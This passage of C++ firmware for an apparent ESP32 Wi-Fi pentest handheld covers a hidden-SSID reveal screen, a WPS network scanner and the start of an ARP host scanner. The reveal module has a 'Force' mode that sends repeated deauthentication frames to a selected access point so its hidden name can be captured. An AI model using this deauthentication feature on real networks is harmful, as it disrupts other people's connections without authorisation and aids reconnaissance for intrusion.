  updateNavLabels(true);
  startListening(true);
  updateRevealStats();
}

static void flushPendingReveal() {
  if (!s_revealPending) {
    return;
  }

  char ssid[33];
  int index = -1;
  portENTER_CRITICAL(&s_revealMux);
  s_revealPending = false;
  index = s_revealIndex;
  strncpy(ssid, s_pendingSsid, sizeof(ssid) - 1);
  ssid[sizeof(ssid) - 1] = '\0';
  portEXIT_CRITICAL(&s_revealMux);

  if (index < 0 || index >= s_count || !ssid[0]) {
    return;
  }

  strncpy(s_aps[index].revealed, ssid, sizeof(s_aps[index].revealed) - 1);
  s_aps[index].revealed[sizeof(s_aps[index].revealed) - 1] = '\0';
  s_aps[index].has_name = true;
  s_forcing = false;
  updateRevealStats();
  updateNavLabels(true);
}

static void handleNavButtons() {
  const unsigned long now = millis();
  if (now - s_lastBtnMs < BTN_DEBOUNCE_MS) {
    (void)isButtonPressedEdge(BTN_LEFT);
    (void)isButtonPressedEdge(BTN_RIGHT);
    (void)isButtonPressedEdge(BTN_UP);
    (void)isButtonPressedEdge(BTN_DOWN);
    return;
  }

  const bool onReveal = (s_selectedIndex >= 0 || s_listenAll);

  if (onReveal) {
    if (isButtonPressedEdge(BTN_LEFT)) {
      toggleForce();
      s_lastBtnMs = now;
      return;
    }
    if (isButtonPressedEdge(BTN_UP) && !s_listening) {
      startListening(false);
      updateRevealStats();
      updateNavLabels(true);
      s_lastBtnMs = now;
      return;
    }
    if (isButtonPressedEdge(BTN_RIGHT)) {
      stopListening();
      s_selectedIndex = -1;
      s_listenAll = false;
      s_revealUiDrawn = false;
      drawScanScreen(true);
      updateNavLabels(false);
      s_lastBtnMs = now;
      return;
    }
    return;
  }

  if (s_scanning) {
    return;
  }

  if (isButtonPressedEdge(BTN_LEFT)) {
    scanHiddenNetworks();
    drawScanScreen(true);
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_UP) && s_currentIndex > 0) {
    s_currentIndex--;
    drawScanScreen(false);
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_DOWN) && s_currentIndex < s_count - 1) {
    s_currentIndex++;
    drawScanScreen(false);
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT) && s_count > 0) {
    openRevealTarget(s_currentIndex, false);
    s_lastBtnMs = now;
  }
}

static void handleTouch() {
  int x, y;
  if (!readTouchXY(x, y)) {
    return;
  }

  static unsigned long lastTouchActionMs = 0;
  const unsigned long now = millis();
  if (now - lastTouchActionMs < 300) {
    return;
  }

  const bool onReveal = (s_selectedIndex >= 0 || s_listenAll);
  bool redraw = false;

  if (!onReveal) {
    const int listMaxY = LIST_FIRST_ROW_Y + (networksPerPage() * LIST_ROW_H);
    if (!s_scanning && y >= LIST_FIRST_ROW_Y && y < listMaxY && s_count > 0) {
      int index = (y - LIST_FIRST_ROW_Y) / LIST_ROW_H + (s_currentPage * networksPerPage());
      if (index >= 0 && index < s_count) {
        soundPlay(SoundFx::Select);
        openRevealTarget(index, false);
        lastTouchActionMs = now;
      }
    } else if (!featureHasTouchNavBar() && !s_scanning && y >= 290 && y <= 320) {
      if (x >= 0 && x <= 57) {
        drawButton(0, 304, 57, 16, "Rescan", true, false);
        soundPlay(SoundFx::Select);
        scanHiddenNetworks();
        drawScanScreen();
        lastTouchActionMs = now;
        redraw = true;
      } else if (x >= 122 && x <= 179 && s_currentIndex > 0) {
        drawButton(117, 304, 57, 16, "Prev", true, false);
        soundPlay(SoundFx::Move);
        s_currentIndex--;
        drawScanScreen(false);
        lastTouchActionMs = now;
        redraw = true;
      } else if (x >= 183 && x <= 240 && s_currentIndex < s_count - 1) {
        drawButton(178, 304, 57, 16, "Next", true, false);
        soundPlay(SoundFx::Move);
        s_currentIndex++;
        drawScanScreen(false);
        lastTouchActionMs = now;
        redraw = true;
      }
    }
  } else {
    if (!featureHasTouchNavBar() && y >= 290 && y <= 320) {
      if (x >= 0 && x <= 57) {
        drawButton(0, 304, 57, 16, s_forcing ? "Stop" : "Force", true, false);
        soundPlay(s_forcing ? SoundFx::ToggleOff : SoundFx::ToggleOn);
        toggleForce();
        lastTouchActionMs = now;
        redraw = true;
      } else if (x >= 183 && x <= 240) {
        drawButton(177, 304, 57, 16, "Back", true, false);
        soundPlay(SoundFx::Back);
        stopListening();
        s_selectedIndex = -1;
        s_listenAll = false;
        s_revealUiDrawn = false;
        drawScanScreen(true);
        updateNavLabels(false);
        lastTouchActionMs = now;
        redraw = true;
      }
    }
  }

  if (redraw) {
    delay(50);
  }
}

static void runUI() {
  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;
  static const unsigned char* icons[ICON_NUM] = {
      bitmap_icon_undo,
      bitmap_icon_go_back};

  if (!s_uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    s_uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;

  switch (animationState) {
    case 0:
      break;
    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;
    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;
    case 3:
      if (activeIcon == 0) {
        stopListening();
        s_selectedIndex = -1;
        s_listenAll = false;
        s_revealUiDrawn = false;
        scanHiddenNetworks();
        drawScanScreen(true);
        updateNavLabels(false);
      }
      animationState = 0;
      activeIcon = -1;
      break;
  }

  static unsigned long lastTouchCheck = 0;
  if (millis() - lastTouchCheck >= 50) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {
              if (i == 1) {
                feature_exit_requested = true;
              } else {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void hopChannelsIfNeeded() {
  if (!s_listening || !s_listenAll || s_count <= 1) {
    return;
  }
  if (millis() - s_lastHopMs < LISTEN_HOP_MS) {
    return;
  }
  s_lastHopMs = millis();
  s_hopPos = (s_hopPos + 1) % s_count;
  uint8_t ch = s_aps[s_hopPos].channel;
  if (ch < 1 || ch > 14) {
    ch = 1;
  }
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
}

static void teardown() {
  wifiAsyncScanAbort(); // Mark 1.33 exit during entry scan
  stopListening();
  WiFi.scanDelete();
  WiFi.disconnect(true, true);
  s_selectedIndex = -1;
  s_listenAll = false;
  s_scanning = false;
  s_revealPending = false;
}

void exit() { // Mark 1.31
  teardown();
  wifiRadioResetForMenu();
  wifiFeatureLog("HiddenSsid", "exit");
}

void hiddenSsidSetup() {
  if (!wifiHeapGuardOk("HiddenSsid")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  updateNavLabels(false);
  featureClearContent(FEATURE_BG);

  setupTouchscreen();
  s_uiDrawn = false;
  s_count = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_selectedIndex = -1;
  s_listenAll = false;
  s_listening = false;
  s_forcing = false;
  s_scanning = false;
  s_mgmtFrames = 0;
  s_ssidHits = 0;
  s_deauthSent = 0;
  s_revealPending = false;

  float currentBatteryVoltage = readBatteryVoltage();
  drawStatusBar(currentBatteryVoltage, true);
  redrawTouchButtonBar();
  runUI();

  tft.drawFastHLine(0, 19, 240, UI_LINE);
  tft.setTextColor(GREEN, FEATURE_BG);
  tft.setTextSize(1);
  tft.setCursor(10, 50);
  tft.println("Initializing...");

  scanHiddenNetworks(); // Mark 1.33 async; checked STA inside
  redrawTouchButtonBar();
}

void hiddenSsidLoop() {
  if (feature_exit_requested) {
    teardown();
    return;
  }

  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    teardown();
    feature_exit_requested = true;
    return;
  }

  tft.drawFastHLine(0, 19, 240, UI_LINE);

  pollHiddenScan(); // Mark 1.33 async entry scan
  handleNavButtons();
  handleTouch();
  flushPendingReveal();
  hopChannelsIfNeeded();
  updateStatusBar();
  runUI();
  maintainTouchNavBar();

  if (feature_exit_requested) {
    teardown();
    return;
  }

  tft.drawFastHLine(0, 19, 240, UI_LINE);

  const bool onReveal = (s_selectedIndex >= 0 || s_listenAll);
  const uint32_t now = millis();

  if (onReveal && s_forcing && s_listening && s_selectedIndex >= 0 &&
      s_selectedIndex < s_count) {
    if (now - s_lastDeauthMs >= DEAUTH_INTERVAL_MS) {
      sendForceDeauth(s_aps[s_selectedIndex].bssid, s_aps[s_selectedIndex].channel);
      s_lastDeauthMs = now;
    }
  }

  if (onReveal && s_listening) {
    if (now - s_lastStatusMs > 500) {
      updateRevealStats();
      s_lastStatusMs = now;
    }
  }
  delay(5); // Mark 1.33 idle yield (audit 32)
}

}  // namespace HiddenSsidReveal


namespace WpsScanner {

#define SCREEN_WIDTH 240
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;
static constexpr int MAX_WPS_APS = 48;
static constexpr unsigned long BTN_DEBOUNCE_MS = 200;

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  int8_t rssi;
  uint8_t channel;
  wifi_auth_mode_t authmode;
};

static WpsAp s_aps[MAX_WPS_APS];
static int s_count = 0;
static int s_currentIndex = 0;
static int s_currentPage = 0;
static bool s_scanning = false;
static bool s_uiDrawn = false;
static unsigned long s_lastBtnMs = 0;
static int s_lastRenderedIndex = -1;
static int s_lastRenderedPage = -1;

static void drawScanScreen(bool fullRedraw);
static void updateNavLabels();
static void runScan();

static int networksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void updateNavLabels() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  setTouchNavLabels("Rescan", "Next", "Exit", "Prev", nullptr);
  redrawTouchButtonBar();
}

static void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {
  FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                           : FeatureUI::ButtonStyle::Secondary;
  FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

static void drawTabBar(const char* leftButton, bool leftDisabled,
                       const char* prevButton, bool prevDisabled,
                       const char* nextButton, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    updateNavLabels();
    return;
  }
  tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);
  if (leftButton && leftButton[0]) {
    drawButton(0, 304, 57, 16, leftButton, false, leftDisabled);
  }
  if (prevButton && prevButton[0]) {
    drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
  }
  if (nextButton && nextButton[0]) {
    drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
  }
}

static int compareWpsAp(const void* a, const void* b) {
  const WpsAp* ap1 = (const WpsAp*)a;
  const WpsAp* ap2 = (const WpsAp*)b;
  return (int)ap2->rssi - (int)ap1->rssi;
}

static const char* authShort(wifi_auth_mode_t mode) {
  switch (mode) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA*";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "ENT";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA3*";
    default: return "?";
  }
}

static void truncCopy(char* dst, size_t dstSz, const char* src, size_t maxChars) {
  if (!dst || dstSz == 0) {
    return;
  }
  if (!src) {
    dst[0] = '\0';
    return;
  }
  size_t n = strlen(src);
  if (n > maxChars) {
    n = maxChars;
  }
  if (n >= dstSz) {
    n = dstSz - 1;
  }
  memcpy(dst, src, n);
  dst[n] = '\0';
}

static void drawApRow(int i, int y, bool isSel) {
  char buf[64];
  char name[16];
  if (s_aps[i].ssid[0]) {
    truncCopy(name, sizeof(name), s_aps[i].ssid, 11);
    if (strlen(s_aps[i].ssid) > 11) {
      strcat(name, "...");
    }
  } else {
    snprintf(name, sizeof(name), "(hidden)");
  }

  snprintf(buf, sizeof(buf), "%02d:%-11s %s %3d Ch%d %s",
           i + 1, name, (s_aps[i].channel >= 32 ? "5G" : "2.4G"), (int)s_aps[i].rssi, (int)s_aps[i].channel,
           authShort(s_aps[i].authmode));

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG);
  tft.print(isSel ? ">" : " ");
  tft.setCursor(10, y);
  tft.setTextColor(isSel ? ORANGE : WHITE);
  tft.println(buf);
}

static void displayScanning() {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  wifiClearBody(TFT_BLACK);
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;
  tft.setTextSize(1);
  tft.setTextColor(GREEN);
  tft.setCursor(10, 50);
  tft.println("Scanning.");
  loading(40, GREEN /* Mark 1.28: was 110x10=1.1s blocking before scan */, 0, 0, 1, true) /* Mark 1.23 animated skull, no 3s freeze */;
  tft.setCursor(10, 65);
  tft.println("Looking for WPS APs.");
}

static void drawScanScreen(bool fullRedraw) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  tft.setTextSize(1);

  if (s_scanning) {
    displayScanning();
    return;
  }

  if (s_count == 0) {
    wifiClearBody(TFT_BLACK);
    s_lastRenderedIndex = -1;
    s_lastRenderedPage = -1;
    tft.setTextColor(GREEN);
    tft.setCursor(10, 50);
    tft.println("No WPS networks found.");
    tft.setCursor(10, 65);
    tft.println("Press Rescan.");
    drawTabBar("Rescan", false, "Prev", true, "Next", true);
    return;
  }

  const int perPage = networksPerPage();
  if (s_currentIndex < 0) {
    s_currentIndex = 0;
  }
  if (s_currentIndex >= s_count) {
    s_currentIndex = max(0, s_count - 1);
  }
  s_currentPage = s_currentIndex / max(1, perPage);

  const bool pageChanged = (s_currentPage != s_lastRenderedPage);
  const bool needFull = fullRedraw || pageChanged || (s_lastRenderedIndex < 0);

  if (!needFull && s_lastRenderedIndex != s_currentIndex) {
    const int prev = s_lastRenderedIndex;
    const int now = s_currentIndex;
    const int start = s_currentPage * perPage;
    if (prev >= start && prev < start + perPage) {
      drawApRow(prev, LIST_FIRST_ROW_Y + (prev - start) * LIST_ROW_H, false);
    }
    if (now >= start && now < start + perPage) {
      drawApRow(now, LIST_FIRST_ROW_Y + (now - start) * LIST_ROW_H, true);
    }
    s_lastRenderedIndex = s_currentIndex;
    return;
  }

  if (!needFull) {
    return;
  }

  wifiClearBody(TFT_BLACK);

  tft.setTextColor(GREEN);
  tft.setCursor(10, LIST_HEADER_Y);
  tft.println("WPS Networks:");

  char page_buf[20];
  snprintf(page_buf, sizeof(page_buf), "Page %d/%d",
           s_currentPage + 1, max(1, (s_count + perPage - 1) / perPage));
  tft.setCursor(180, LIST_HEADER_Y);
  tft.setTextColor(GREEN);
  tft.println(page_buf);

  int y = LIST_FIRST_ROW_Y;
  const int start_index = s_currentPage * perPage;
  const int end_index = min(start_index + perPage, s_count);
  for (int i = start_index; i < end_index && y < wifiListBottomY(); i++) {
    drawApRow(i, y, i == s_currentIndex);
    y += LIST_ROW_H;
  }

  drawTabBar("Rescan", false, "Prev", s_currentIndex <= 0, "Next",
             s_currentIndex >= s_count - 1);
  s_lastRenderedIndex = s_currentIndex;
  s_lastRenderedPage = s_currentPage;
}

/* Reaudit 4: WPS list was always empty. Arduino's scan-done
 * handler already drained the driver records into its own cache
 * (which has no WPS flag), so the second esp_wifi_scan_get_ap_
 * records() here returned nothing. Fix: raw scan owned by WPS.
 * WiFi.scanDelete() clears Arduino's SCANNING bit first, so its
 * handler ignores our scan ("started by other") and the records
 * stay in the driver for us. Completion via our own WIFI_EVENT_
 * SCAN_DONE handler; records land in a static buffer (no malloc
 * OOM path, reaudit 26). Exit stays alive while scanning. */
static wifi_ap_record_t s_wpsRawRec[64];
static volatile bool s_wpsRawDone = false;
static volatile bool s_wpsRawActive = false;
static uint32_t s_wpsRawT0 = 0;
static bool s_wpsHandlerRegistered = false;
static void wpsScanDoneHandler(void*, esp_event_base_t, int32_t id, void*) {
  if (id == WIFI_EVENT_SCAN_DONE && s_wpsRawActive) s_wpsRawDone = true;
}
static void finishWpsScan(bool ok) {
  s_count = 0;
  if (ok) {
    uint16_t apNum = 0;
    if (esp_wifi_scan_get_ap_num(&apNum) == ESP_OK) {
      wifiPublishScanCount((int)apNum); // Mark 1.34 header: total APs, not WPS-only
    }
    if (apNum > 0) {
      if (apNum > 64) apNum = 64;
      uint16_t got = apNum;
      if (esp_wifi_scan_get_ap_records(&got, s_wpsRawRec) == ESP_OK) {
        for (uint16_t i = 0; i < got && s_count < MAX_WPS_APS; i++) {
          if (!s_wpsRawRec[i].wps) continue;
          WpsAp& e = s_aps[s_count];
          truncCopy(e.ssid, sizeof(e.ssid), (const char*)s_wpsRawRec[i].ssid, 32);
          memcpy(e.bssid, s_wpsRawRec[i].bssid, 6);
          e.rssi = s_wpsRawRec[i].rssi;
          e.channel = s_wpsRawRec[i].primary;
          e.authmode = s_wpsRawRec[i].authmode;
          s_count++;
        }
      }
    }
    (void)esp_wifi_clear_ap_list(); // free any records past our cap
  }
  if (s_count > 1) qsort(s_aps, s_count, sizeof(WpsAp), compareWpsAp);
  s_wpsRawActive = false;
  s_scanning = false;
  s_lastRenderedPage = -1;
  soundPlay(s_count > 0 ? SoundFx::ScanDone : SoundFx::Error);
  drawScanScreen(true);
  updateNavLabels();
}
static void runScan() {
  if (s_scanning) return;
  s_scanning = true;
  s_count = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_lastRenderedPage = -1;
  displayScanning();
  updateNavLabels();
  pauseBackgroundRadioTasks();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.scanDelete(); // Arduino must not claim this scan (see above)
  bool started = false;
  if (wifiModeChecked(WIFI_STA, "WpsScanner")) {
    WiFi.disconnect();
    wifiApplyStaRadioProfile(); // Mark 1.34 dual-band ax scan
    delay(40);
    if (!s_wpsHandlerRegistered) {
      s_wpsHandlerRegistered =
          esp_event_handler_register(WIFI_EVENT, WIFI_EVENT_SCAN_DONE,
                                     &wpsScanDoneHandler, nullptr) == ESP_OK;
    }
    wifi_scan_config_t cfg = {};
    cfg.show_hidden = true;
    cfg.scan_type = WIFI_SCAN_TYPE_ACTIVE;
    cfg.scan_time.active.min = 100;
    cfg.scan_time.active.max = wifiStaScanMsPerChannel();
    s_wpsRawDone = false;
    s_wpsRawActive = true;
    s_wpsRawT0 = millis();
    started = s_wpsHandlerRegistered &&
              esp_wifi_scan_start(&cfg, false) == ESP_OK;
    if (started) soundPlay(SoundFx::ScanStart);
  }
  if (!started) {
    s_wpsRawActive = false;
    s_scanning = false;
    drawScanScreen(true); // reaudit 25 draw first, error last
    wifiShowRadioError("WPS Scanner", "STA scan failed");
  }
}
static void pollWpsScan() {
  if (!s_scanning) return;
  if (s_wpsRawDone) { finishWpsScan(true); return; }
  if (millis() - s_wpsRawT0 > 25000u) {
    (void)esp_wifi_scan_stop();
    (void)esp_wifi_clear_ap_list();
    finishWpsScan(false);
  }
}
static void handleNavButtons() {
  const unsigned long now = millis();
  if (now - s_lastBtnMs < BTN_DEBOUNCE_MS) {
    (void)isButtonPressedEdge(BTN_LEFT);
    (void)isButtonPressedEdge(BTN_RIGHT);
    (void)isButtonPressedEdge(BTN_UP);
    (void)isButtonPressedEdge(BTN_DOWN);
    return;
  }

  if (s_scanning) { // Mark 1.33 async scan: only Exit (loop top) acts
    return;
  }
  if (isButtonPressedEdge(BTN_LEFT)) {
    soundPlay(SoundFx::Select);
    runScan();
    s_lastBtnMs = now;
    return;
  }

  const int perPage = networksPerPage();
  if (isButtonPressedEdge(BTN_DOWN)) {
    if (s_count > 0) {
      soundPlay(SoundFx::Move);
      s_currentIndex = (s_currentIndex + 1) % s_count;
      drawScanScreen(false);
    }
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_UP)) {
    if (s_count > 0) {
      soundPlay(SoundFx::Move);
      s_currentIndex = (s_currentIndex - 1 + s_count) % s_count;
      drawScanScreen(false);
    }
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_RIGHT)) {
    if (s_count > perPage) {
      soundPlay(SoundFx::Move);
      const int pages = (s_count + perPage - 1) / perPage;
      s_currentPage = (s_currentPage + 1) % pages;
      s_currentIndex = s_currentPage * perPage;
      drawScanScreen(true);
    }
    s_lastBtnMs = now;
    return;
  }
}

static void handleTouch() {
  int x, y;
  if (!feature_active || s_scanning || !readTouchXY(x, y)) {
    return;
  }

  const int perPage = networksPerPage();
  if (y >= LIST_FIRST_ROW_Y && y < wifiListBottomY() && s_count > 0) {
    const int row = (y - LIST_FIRST_ROW_Y) / LIST_ROW_H;
    const int idx = s_currentPage * perPage + row;
    if (row >= 0 && row < perPage && idx < s_count) {
      soundPlay(SoundFx::Move);
      s_currentIndex = idx;
      drawScanScreen(false);
      delay(120);
    }
  }
}

static void runUI() {
  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;
  static const unsigned char* icons[ICON_NUM] = {
      bitmap_icon_undo,
      bitmap_icon_go_back};

  if (!s_uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    s_uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;

  switch (animationState) {
    case 0:
      break;
    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;
    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;
    case 3:
      if (activeIcon == 0) {
        runScan();
      }
      animationState = 0;
      activeIcon = -1;
      break;
  }

  static unsigned long lastTouchCheck = 0;
  if (millis() - lastTouchCheck >= 50) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {
              if (i == 1) {
                feature_exit_requested = true;
              } else {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void teardown() {
  if (s_wpsRawActive) (void)esp_wifi_scan_stop(); // reaudit 4 raw scan
  s_wpsRawActive = false;
  s_wpsRawDone = false;
  (void)esp_wifi_clear_ap_list();
  WiFi.scanDelete();
  WiFi.disconnect(true, true);
  s_scanning = false;
}

void exit() { // Mark 1.31
  teardown();
  wifiRadioResetForMenu();
  wifiFeatureLog("WpsScanner", "exit");
}

void wpsScannerSetup() {
  if (!wifiHeapGuardOk("WpsScanner")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  featureClearContent(FEATURE_BG);

  setupTouchscreen();
  s_uiDrawn = false;
  s_count = 0;
  s_currentIndex = 0;
  s_currentPage = 0;
  s_scanning = false;
  s_lastRenderedIndex = -1;
  s_lastRenderedPage = -1;

  float v = readBatteryVoltage();
  drawStatusBar(v, true);
  redrawTouchButtonBar();
  runUI();
  updateNavLabels();

  tft.drawFastHLine(0, 19, 240, UI_LINE);
  runScan();
}

void wpsScannerLoop() {
  if (feature_exit_requested) {
    teardown();
    return;
  }
  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    teardown();
    feature_exit_requested = true;
    return;
  }

  pollWpsScan(); // Mark 1.33 async entry scan
  handleNavButtons();
  handleTouch();
  updateStatusBar();
  runUI();
  maintainTouchNavBar();

  if (feature_exit_requested) {
    teardown();
  }
  delay(5); // Mark 1.33 idle yield (audit 32)
}

}  // namespace WpsScanner


namespace ArpScanner {

#define SCREEN_WIDTH 240
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;
static constexpr int MAX_APS = 40;
static constexpr int MAX_HOSTS = 64;
static constexpr unsigned long BTN_DEBOUNCE_MS = 200;
static constexpr uint32_t CONNECT_TIMEOUT_MS = 15000;
static constexpr int ARP_BATCH = 8;
static constexpr int ARP_BATCH_WAIT_MS = 80;
static constexpr int ARP_MAX_HOSTS_SWEEP = 254;

enum class Phase : uint8_t {
  ApList = 0,
  Hosts
};

struct ApEntry {
  char ssid[33];
  uint8_t bssid[6];
  int8_t rssi;
  uint8_t channel;
  wifi_auth_mode_t authmode;
};

struct HostEntry {
  uint32_t ip;  // same packing as IPAddress uint32_t
  uint8_t mac[6];
};

static ApEntry s_aps[MAX_APS];
static int s_apCount = 0;
static HostEntry s_hosts[MAX_HOSTS];
static int s_hostCount = 0;

static Phase s_phase = Phase::ApList;
static int s_currentIndex = 0;
static int s_currentPage = 0;
static bool s_scanning = false;
static bool s_uiDrawn = false;
static unsigned long s_lastBtnMs = 0;
static int s_lastRenderedIndex = -1;
static int s_lastRenderedPage = -1;
static char s_joinedSsid[33] = {0};

static void drawScreen(bool fullRedraw);
static void updateNavLabels();
static void scanAccessPoints();
static void joinSelectedAp();
static void runArpSweep();
static void disconnectSta();

static int networksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void updateNavLabels() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (s_phase == Phase::ApList) {
    setTouchNavLabels("Rescan", "Next", "Exit", "Prev", "Join");
  } else {
    setTouchNavLabels("Rescan", "Next", "Exit", "Prev", "Back");
  }
  redrawTouchButtonBar();
}

static void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {
  FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                           : FeatureUI::ButtonStyle::Secondary;
  FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

static void drawTabBar(const char* leftButton, bool leftDisabled,
                       const char* prevButton, bool prevDisabled,
                       const char* nextButton, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    updateNavLabels();
    return;
  }
  tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);
  if (leftButton && leftButton[0]) {
    drawButton(0, 304, 57, 16, leftButton, false, leftDisabled);
  }
  if (prevButton && prevButton[0]) {
    drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
  }
  if (nextButton && nextButton[0]) {
    drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
  }
}

static int compareApRssi(const void* a, const void* b) {
  const ApEntry* ap1 = (const ApEntry*)a;
  const ApEntry* ap2 = (const ApEntry*)b;
  return (int)ap2->rssi - (int)ap1->rssi;
}

static int compareHostIp(const void* a, const void* b) {
  const HostEntry* h1 = (const HostEntry*)a;
  const HostEntry* h2 = (const HostEntry*)b;
  if (h1->ip < h2->ip) return -1;
  if (h1->ip > h2->ip) return 1;
  return 0;
}

static const char* authShort(wifi_auth_mode_t mode) {
  switch (mode) {
    case WIFI_AUTH_OPEN: return "OPEN";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA*";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "ENT";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA3*";
    default: return "?";
  }
}

static void truncCopy(char* dst, size_t dstSz, const char* src, size_t maxChars) {
  if (!dst || dstSz == 0) {
    return;
  }
  if (!src) {
    dst[0] = '\0';
